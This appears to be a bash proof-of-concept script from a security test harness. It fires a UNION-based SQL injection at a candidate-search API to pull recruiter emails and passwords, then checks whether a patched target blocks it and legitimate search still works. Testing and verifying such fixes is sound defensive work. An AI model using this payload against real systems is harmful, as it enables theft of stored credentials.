#!/usr/bin/env bash
# V01 - Inyeccion SQL (CWE-89). UNION hacia la tabla recruiters.
POC_ID=V01; source "$(dirname "$0")/lib.sh"
PAYLOAD="Customer support' UNION SELECT id,email,password FROM recruiters-- "
RESP="$(curl -s --get "$BASE/api/candidates/search" --data-urlencode "role=$PAYLOAD")"
record "GET /api/candidates/search (payload UNION)" "$RESP"
LEGIT="$(curl -s --get "$BASE/api/candidates/search" --data-urlencode "role=Customer support")"
record "GET legitimo role=Customer support" "$LEGIT"
if [ "$TARGET" = vulnerable ]; then
  echo "$RESP" | grep -q "dana-password-123" && pass "contrasenas de recruiters exfiltradas via UNION" || fail "no se exfiltraron datos"
else
  echo "$RESP" | grep -q "dana-password-123" && fail "la inyeccion aun funciona"
  echo "$LEGIT" | grep -q "Lucia Ferro" && pass "payload neutralizado y busqueda legitima OK" || fail "la busqueda legitima se rompio"
fi
